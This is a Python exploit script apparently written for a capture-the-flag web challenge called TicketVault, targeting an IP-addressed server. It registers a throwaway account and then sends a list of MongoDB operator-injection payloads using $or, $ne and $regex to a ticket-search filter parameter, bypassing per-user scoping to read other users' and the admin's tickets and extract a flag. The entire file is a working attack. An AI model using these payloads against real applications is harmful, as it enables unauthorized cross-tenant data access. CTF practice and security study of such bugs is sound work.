#!/usr/bin/env python3
# =============================================================================
# TicketVault - Africa battleCTF 2026 Qualifier (web, 30 pts)
# Operator: r00tK1ngX | Team: DTU_CTF
# Vulnerability: NoSQL (MongoDB) operator injection in /tickets/search?filter=
#   buildScopedFilter() merges an attacker-controlled JSON document INTO the
#   ownership filter -> $or / $ne operators survive -> cross-tenant read (BOLA).
# One-shot PoC: register -> plant ticket -> inject $or -> read admin post-mortem
# =============================================================================
import re
import sys
import json
import random
import string

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://144.217.91.111:3001"
FLAG_RE = re.compile(rb"[A-Za-z0-9_]*CTF\{[^}]{4,80}\}")

def banner(msg):
    print(f"\n[>>] {msg}")

def main():
    s = requests.Session()
    user = "op_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    pwd = "P@ssw0rd-" + "".join(random.choices(string.hexdigits, k=6))

    banner(f"target = {BASE}")
    banner(f"registering throwaway account: {user}")

    # --- 1. register (auto-login: POST /register sets req.session.username) ---
    r = s.post(f"{BASE}/register", data={"username": user, "password": pwd},
               allow_redirects=True, timeout=20)
    assert "TicketVault" in r.text, "register failed"
    print(f"[+] session established as {user}")

    # --- 2. weaponisation check: plant a benign ticket of our own ---
    s.post(f"{BASE}/tickets", data={"subject": "recon", "content": "own ticket marker"},
           allow_redirects=True, timeout=20)

    # --- 3. THE BUG: $or bypasses the {owner: <me>} scoping ---
    payloads = [
        {"$or": [{"owner": {"$ne": user}}]},                    # classic BOLA bypass
        {"$or": [{"owner": "admin"}]},                          # targeted
        {"$or": [{"owner": {"$regex": ".*"}}]},                 # regex fallback
        {"owner": {"$ne": user}},                               # naive merge
    ]

    flag = None
    for i, p in enumerate(payloads, 1):
        q = json.dumps(p, separators=(",", ":"))
        banner(f"payload #{i}: filter={q}")
        r = s.get(f"{BASE}/tickets/search", params={"filter": q}, timeout=20)
        print(f"[i] HTTP {r.status_code} / {len(r.content)} bytes")
        m = FLAG_RE.search(r.content)
        if m:
            flag = m.group(0).decode()
            print(open("/dev/stdout", "w") if False else "")
            print(r.text[:6000])
            break
        for subj in re.findall(r"<h3>(.*?)</h3>", r.text):
            print(f"    ticket subject read: {subj}")

    if not flag:
        print("[-] no flag leaked")
        return 1

    print(f"\n[FLAG] {flag}")
    return 0

if __name__ == "__main__":
    sys.exit(main())
